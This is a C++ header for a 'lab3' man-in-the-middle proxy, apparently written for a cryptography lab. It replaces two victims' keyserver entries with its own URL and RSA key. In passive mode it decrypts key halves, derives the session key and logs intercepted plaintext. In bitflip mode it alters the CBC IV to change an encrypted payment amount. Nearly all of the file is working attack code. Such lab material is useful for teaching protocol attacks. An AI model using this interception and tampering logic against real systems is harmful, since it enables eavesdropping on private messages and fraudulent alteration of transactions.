#ifndef PROXY_HPP
#define PROXY_HPP

#include "common.hpp"
#include "rsa.hpp"

#include <atomic>
#include <cstddef>
#include <cstdint>
#include <functional>
#include <httplib.h>
#include <memory>
#include <mutex>
#include <nlohmann/json.hpp>
#include <optional>
#include <string>
#include <thread>
#include <unordered_map>
#include <utility>
#include <vector>

namespace lab3 {

class ProxyNode {
public:
  ProxyNode(std::string public_url, std::string control_token)
      : public_url_(std::move(public_url)),
        control_token_(std::move(control_token)),
        logger_("proxy") {
    if (!is_valid_http_url(public_url_)) {
      throw std::invalid_argument("Invalid PUBLIC_URL");
    }
    if (control_token_.empty()) {
      throw std::invalid_argument("CONTROL_TOKEN cannot be empty");
    }
    ensure_openssl_providers();
    proxy_keypair_ = generate_rsa_keypair();
    logger_.log("-", "KEYGEN bits=2048 e=65537");
    setup_routes();
  }

  ~ProxyNode() {
    stop();
  }

  bool listen(const std::string& host, int port) {
    logger_.log("-", "START host=" + host + " port=" + std::to_string(port));
    return server_.listen(host, port);
  }

  int bind_to_any_port(const std::string& host) {
    return server_.bind_to_any_port(host);
  }

  bool listen_after_bind() {
    return server_.listen_after_bind();
  }

  void wait_until_ready() {
    server_.wait_until_ready();
  }

  void stop() {
    server_.stop();
    join_all_workers();
  }

  void wait_for_workers() {
    join_all_workers();
  }

  std::string logs() const {
    return logger_.dump();
  }

private:
  struct VictimRecord {
    std::string client_id;
    std::string original_url;
    RsaPublicKey original_pub;
    nlohmann::json original_pub_json;
  };

  struct ProxySession {
    std::mutex mtx;
    std::string initiator_id;
    std::string responder_id;
    std::optional<AlgorithmSpec> chosen_alg;
    std::vector<uint8_t> key_a;
    std::vector<uint8_t> key_b;
    std::vector<uint8_t> shared_key;
    bool first_msg_seen = false;
  };

  bool check_token(const httplib::Request& req, httplib::Response& res) {
    if (!req.has_header("X-Control-Token")) {
      res.status = 401;
      res.set_content(R"({"error":"unauthorized"})", "application/json");
      return false;
    }
    const std::string provided = req.get_header_value("X-Control-Token");
    if (!verify_control_token(control_token_, provided)) {
      res.status = 401;
      res.set_content(R"({"error":"unauthorized"})", "application/json");
      return false;
    }
    return true;
  }

  void spawn_worker(std::function<void()> fn) {
    std::lock_guard<std::mutex> lock(workers_mutex_);
    auto it = workers_.begin();
    while (it != workers_.end()) {
      if (it->first->load()) {
        if (it->second.joinable()) it->second.join();
        it = workers_.erase(it);
      } else {
        ++it;
      }
    }
    auto done = std::make_shared<std::atomic<bool>>(false);
    workers_.emplace_back(done, std::thread([done, task = std::move(fn)]() {
      try {
        task();
      } catch (...) {
      }
      done->store(true);
    }));
  }

  void join_all_workers() {
    std::vector<std::pair<std::shared_ptr<std::atomic<bool>>, std::thread>> local;
    {
      std::lock_guard<std::mutex> lock(workers_mutex_);
      local.swap(workers_);
    }
    for (auto& entry : local) {
      if (entry.second.joinable()) {
        entry.second.join();
      }
    }
  }

  std::shared_ptr<ProxySession> get_or_create_session(const std::string& sid) {
    std::lock_guard<std::mutex> lock(sessions_mutex_);
    auto it = sessions_.find(sid);
    if (it != sessions_.end()) return it->second;
    auto ps = std::make_shared<ProxySession>();
    sessions_[sid] = ps;
    return ps;
  }

  void forward_envelope(const std::string& url, const Envelope& env) {
    const HttpResult res =
        http_post_json(normalize_url(url), "/inbox", envelope_to_json(env).dump(), 45);
    if (!res.network_ok || (res.status != 200 && res.status != 202)) {
      logger_.log(
          env.session_id,
          "FORWARD_FAILED type=" + env.type + " to=" + env.to +
              " status=" + std::to_string(res.status) + " err=" + res.error);
      return;
    }
    logger_.log(
        env.session_id,
        "FORWARD_OK type=" + env.type + " from=" + env.from + " to=" + env.to);
  }

  void handle_intercept(
      const Envelope& env,
      const VictimRecord& target,
      const std::string& mode,
      const std::string& orig_amount,
      const std::string& target_amount) {
    logger_.log(
        env.session_id,
        "INTERCEPT mode=" + mode + " type=" + env.type + " from=" + env.from +
            " to=" + env.to);

    auto ps = get_or_create_session(env.session_id);
    Envelope out_env = env;

    if (env.type == "hello") {
      {
        std::lock_guard<std::mutex> lock(ps->mtx);
        ps->initiator_id = env.from;
      }
      forward_envelope(target.original_url, out_env);
      return;
    }

    if (env.type == "ack") {
      try {
        const std::vector<uint8_t> decoded = base64_decode(env.payload);
        const std::string raw_json(decoded.begin(), decoded.end());
        const nlohmann::json j = nlohmann::json::parse(raw_json);
        if (j.is_object() && j.contains("chosen") && !j["chosen"].is_null()) {
          AlgorithmSpec spec;
          std::string err;
          if (parse_algorithm_spec(j["chosen"], spec, err)) {
            std::lock_guard<std::mutex> lock(ps->mtx);
            ps->responder_id = env.from;
            ps->chosen_alg = spec;
            logger_.log(
                env.session_id,
                "SESSION_CHOSEN " + algorithm_to_json(spec).dump());
          }
        } else {
          std::lock_guard<std::mutex> lock(ps->mtx);
          ps->responder_id = env.from;
          logger_.log(env.session_id, "SESSION_CHOSEN null");
        }
      } catch (const std::exception& ex) {
        logger_.log(env.session_id, std::string("ACK_PARSE_ERROR err=") + ex.what());
      }
      forward_envelope(target.original_url, out_env);
      return;
    }

    if (env.type == "bye") {
      logger_.log(env.session_id, "INTERCEPT_BYE");
      forward_envelope(target.original_url, out_env);
      return;
    }

    if (mode == "passive") {
      if (env.type == "halfsecret") {
        try {
          const std::vector<uint8_t> ct = base64_decode(env.payload);
          const std::vector<uint8_t> secret = rsa_oaep_decrypt(proxy_keypair_.priv, ct);
          if (secret.size() != 32) {
            throw std::runtime_error("halfsecret size is not 32");
          }
          {
            std::lock_guard<std::mutex> lock(ps->mtx);
            bool is_initiator = false;
            if (!ps->initiator_id.empty()) {
              is_initiator = (env.from == ps->initiator_id);
            } else {
              is_initiator = ps->key_a.empty();
            }
            if (is_initiator) {
              ps->key_a = secret;
              logger_.log(env.session_id, "MITM_KEY_A hex=" + bytes_to_hex(secret));
            } else {
              ps->key_b = secret;
              logger_.log(env.session_id, "MITM_KEY_B hex=" + bytes_to_hex(secret));
            }
            if (!ps->key_a.empty() && !ps->key_b.empty() && ps->chosen_alg.has_value() &&
                is_supported_algorithm(*ps->chosen_alg)) {
              const std::size_t key_len = symmetric_key_length(ps->chosen_alg->cipher);
              ps->shared_key = derive_shared_key(ps->key_a, ps->key_b, key_len);
              logger_.log(env.session_id, "MITM_SHARED_KEY K=" + bytes_to_hex(ps->shared_key));
            }
          }
          const std::vector<uint8_t> reenc = rsa_oaep_encrypt(target.original_pub, secret);
          out_env.payload = base64_encode(reenc);
          forward_envelope(target.original_url, out_env);
        } catch (const std::exception& ex) {
          logger_.log(env.session_id, std::string("MITM_HALFSECRET_ERROR err=") + ex.what());
        }
        return;
      }

      if (env.type == "msg") {
        std::optional<AlgorithmSpec> chosen;
        std::vector<uint8_t> shared_key;
        {
          std::lock_guard<std::mutex> lock(ps->mtx);
          chosen = ps->chosen_alg;
          shared_key = ps->shared_key;
        }
        if (chosen.has_value() && !shared_key.empty() && is_supported_algorithm(*chosen)) {
          try {
            const std::vector<uint8_t> payload_bytes = base64_decode(env.payload);
            const std::vector<uint8_t> pt =
                decrypt_message_payload(*chosen, shared_key, payload_bytes);
            const std::string text(pt.begin(), pt.end());
            if (is_valid_utf8(text)) {
              logger_.log(
                  env.session_id,
                  "MITM_PLAINTEXT from=" + env.from + " to=" + env.to + " text=" + text);
            } else {
              logger_.log(
                  env.session_id,
                  "MITM_PLAINTEXT_HEX from=" + env.from + " to=" + env.to +
                      " hex=" + bytes_to_hex(pt));
            }
          } catch (const std::exception& ex) {
            logger_.log(env.session_id, std::string("MITM_DECRYPT_ERROR err=") + ex.what());
          }
        } else {
          logger_.log(env.session_id, "MITM_MSG_SKIPPED reason=missing_key_or_alg");
        }
        forward_envelope(target.original_url, out_env);
        return;
      }
    }

    if (mode == "bitflip" && env.type == "msg") {
      bool should_attempt = false;
      std::optional<AlgorithmSpec> chosen;
      {
        std::lock_guard<std::mutex> lock(ps->mtx);
        if (!ps->first_msg_seen) {
          ps->first_msg_seen = true;
          should_attempt = true;
          chosen = ps->chosen_alg;
        }
      }
      if (should_attempt) {
        if (!chosen.has_value() || chosen->mode != "CBC" || chosen->blocksize != 16) {
          logger_.log(env.session_id, "BITFLIP_SKIPPED reason=not_cbc_blocksize_16");
        } else {
          try {
            std::vector<uint8_t> raw = base64_decode(env.payload);
            if (raw.size() < 32 || (raw.size() - 16) % 16 != 0) {
              logger_.log(env.session_id, "BITFLIP_SKIPPED reason=invalid_ciphertext_size");
            } else {
              const std::string p1_orig = "OSSZEG=" + orig_amount;
              const std::string p1_target = "OSSZEG=" + target_amount;
              for (std::size_t i = 0; i < 16; ++i) {
                raw[i] = static_cast<uint8_t>(
                    raw[i] ^ static_cast<uint8_t>(p1_orig[i]) ^
                    static_cast<uint8_t>(p1_target[i]));
              }
              out_env.payload = base64_encode(raw);
              logger_.log(
                  env.session_id,
                  "BITFLIP_APPLIED orig=" + orig_amount + " target=" + target_amount);
            }
          } catch (const std::exception& ex) {
            logger_.log(env.session_id, std::string("BITFLIP_SKIPPED err=") + ex.what());
          }
        }
      }
      forward_envelope(target.original_url, out_env);
      return;
    }

    forward_envelope(target.original_url, out_env);
  }

  void setup_routes() {
    server_.Get("/health", [](const httplib::Request&, httplib::Response& res) {
      res.status = 200;
      res.set_content(R"({"status":"ok"})", "application/json");
    });

    server_.Get("/log", [this](const httplib::Request& req, httplib::Response& res) {
      if (!check_token(req, res)) return;
      res.status = 200;
      res.set_content(logger_.dump(), "text/plain; charset=utf-8");
    });

    server_.Post("/control/attack", [this](const httplib::Request& req, httplib::Response& res) {
      if (!check_token(req, res)) return;
      nlohmann::json body;
      try {
        body = nlohmann::json::parse(req.body);
      } catch (const std::exception&) {
        res.status = 400;
        res.set_content(R"({"error":"invalid json"})", "application/json");
        return;
      }
      if (!body.is_object() ||
          !body.contains("keyserver") || !body["keyserver"].is_string() ||
          !body.contains("victims") || !body["victims"].is_array() ||
          !body.contains("mode") || !body["mode"].is_string()) {
        res.status = 400;
        res.set_content(R"({"error":"missing required fields"})", "application/json");
        return;
      }
      const std::string ks_url = body["keyserver"].get<std::string>();
      if (!is_valid_http_url(ks_url)) {
        res.status = 400;
        res.set_content(R"({"error":"invalid keyserver url"})", "application/json");
        return;
      }
      const auto& vj = body["victims"];
      if (vj.size() != 2 || !vj[0].is_string() || !vj[1].is_string()) {
        res.status = 400;
        res.set_content(R"({"error":"victims must contain 2 client_id strings"})", "application/json");
        return;
      }
      const std::string v0 = vj[0].get<std::string>();
      const std::string v1 = vj[1].get<std::string>();
      if (!is_valid_client_id(v0) || !is_valid_client_id(v1) || v0 == v1) {
        res.status = 400;
        res.set_content(R"({"error":"victims must be 2 distinct valid client_ids"})", "application/json");
        return;
      }
      const std::string mode = body["mode"].get<std::string>();
      if (mode != "passive" && mode != "bitflip") {
        res.status = 400;
        res.set_content(R"({"error":"mode must be passive or bitflip"})", "application/json");
        return;
      }
      std::string orig_amount;
      std::string target_amount;
      if (mode == "bitflip") {
        if (!body.contains("original_amount") || !body["original_amount"].is_string() ||
            !body.contains("target_amount") || !body["target_amount"].is_string()) {
          res.status = 400;
          res.set_content(
              R"({"error":"original_amount and target_amount are required for bitflip"})",
              "application/json");
          return;
        }
        orig_amount = body["original_amount"].get<std::string>();
        target_amount = body["target_amount"].get<std::string>();
        if (!is_valid_amount(orig_amount) || !is_valid_amount(target_amount)) {
          res.status = 400;
          res.set_content(R"({"error":"amounts must be 9 digits"})", "application/json");
          return;
        }
      }

      const std::string normalized_ks = normalize_url(ks_url);
      std::unordered_map<std::string, VictimRecord> fetched;
      for (const std::string& vid : {v0, v1}) {
        const HttpResult lres = http_get(normalized_ks, "/lookup/" + vid, 45);
        if (!lres.network_ok || lres.status >= 500) {
          res.status = 502;
          res.set_content(R"({"error":"keyserver unreachable"})", "application/json");
          return;
        }
        if (lres.status == 404) {
          res.status = 404;
          res.set_content(R"({"error":"victim not found"})", "application/json");
          return;
        }
        if (lres.status != 200) {
          res.status = 502;
          res.set_content(R"({"error":"victim lookup failed"})", "application/json");
          return;
        }
        try {
          const nlohmann::json j = nlohmann::json::parse(lres.body);
          if (!j.is_object() || !j.contains("url") || !j["url"].is_string() ||
              !j.contains("pubkey")) {
            res.status = 502;
            res.set_content(R"({"error":"invalid victim record"})", "application/json");
            return;
          }
          VictimRecord rec;
          rec.client_id = vid;
          rec.original_url = j["url"].get<std::string>();
          if (!is_valid_http_url(rec.original_url)) {
            res.status = 502;
            res.set_content(R"({"error":"invalid victim url"})", "application/json");
            return;
          }
          std::string err;
          if (!validate_pubkey_json(j["pubkey"], rec.original_pub, err)) {
            res.status = 502;
            res.set_content(R"({"error":"invalid victim pubkey"})", "application/json");
            return;
          }
          rec.original_pub_json = nlohmann::json{
              {"n", j["pubkey"]["n"].get<std::string>()},
              {"e", "AQAB"},
          };
          fetched[vid] = std::move(rec);
          logger_.log("-", "SAVED_ORIGINAL victim=" + vid + " url=" + fetched[vid].original_url);
        } catch (const std::exception&) {
          res.status = 502;
          res.set_content(R"({"error":"invalid victim json"})", "application/json");
          return;
        }
      }

      const nlohmann::json proxy_pub_json = pubkey_to_json(proxy_keypair_.pub);
      for (const std::string& vid : {v0, v1}) {
        const nlohmann::json reg_body{
            {"client_id", vid},
            {"url", public_url_},
            {"pubkey", mode == "passive" ? proxy_pub_json : fetched[vid].original_pub_json},
        };
        const HttpResult rres =
            http_post_json(normalized_ks, "/register", reg_body.dump(), 45);
        if (!rres.network_ok || rres.status != 200) {
          logger_.log("-", "OVERWRITE_FAILED victim=" + vid + " status=" + std::to_string(rres.status));
          res.status = 502;
          res.set_content(R"({"error":"failed to overwrite keyserver entry"})", "application/json");
          return;
        }
        logger_.log("-", "OVERWRITE_OK victim=" + vid + " mode=" + mode);
      }

      {
        std::lock_guard<std::mutex> lock(state_mutex_);
        mode_ = mode;
        original_amount_ = orig_amount;
        target_amount_ = target_amount;
        victims_ = std::move(fetched);
      }
      {
        std::lock_guard<std::mutex> lock(sessions_mutex_);
        sessions_.clear();
      }
      logger_.log("-", "ATTACK_ARMED mode=" + mode + " victims=" + v0 + "," + v1);
      res.status = 200;
      res.set_content(R"({"status":"ok"})", "application/json");
    });

    server_.Post("/inbox", [this](const httplib::Request& req, httplib::Response& res) {
      nlohmann::json body;
      try {
        body = nlohmann::json::parse(req.body);
      } catch (const std::exception&) {
        res.status = 400;
        res.set_content(R"({"error":"invalid json"})", "application/json");
        return;
      }
      Envelope env;
      std::string err;
      if (!parse_envelope(body, env, err)) {
        res.status = 400;
        res.set_content(nlohmann::json{{"error", err}}.dump(), "application/json");
        return;
      }

      VictimRecord target;
      std::string mode;
      std::string orig_amount;
      std::string target_amount;
      {
        std::lock_guard<std::mutex> lock(state_mutex_);
        auto it = victims_.find(env.to);
        if (it == victims_.end()) {
          logger_.log(env.session_id, "UNKNOWN_VICTIM to=" + env.to);
          res.status = 404;
          res.set_content(R"({"error":"unknown victim"})", "application/json");
          return;
        }
        target = it->second;
        mode = mode_;
        orig_amount = original_amount_;
        target_amount = target_amount_;
      }

      res.status = 202;
      res.set_content(R"({"status":"accepted"})", "application/json");
      spawn_worker([this, env = std::move(env), target = std::move(target), mode, orig_amount, target_amount]() {
        handle_intercept(env, target, mode, orig_amount, target_amount);
      });
    });
  }

  std::string public_url_;
  std::string control_token_;
  RsaKeyPair proxy_keypair_;
  Logger logger_;
  httplib::Server server_;

  std::mutex state_mutex_;
  std::string mode_;
  std::string original_amount_;
  std::string target_amount_;
  std::unordered_map<std::string, VictimRecord> victims_;

  std::mutex sessions_mutex_;
  std::unordered_map<std::string, std::shared_ptr<ProxySession>> sessions_;

  std::mutex workers_mutex_;
  std::vector<std::pair<std::shared_ptr<std::atomic<bool>>, std::thread>> workers_;
};

}

#endif
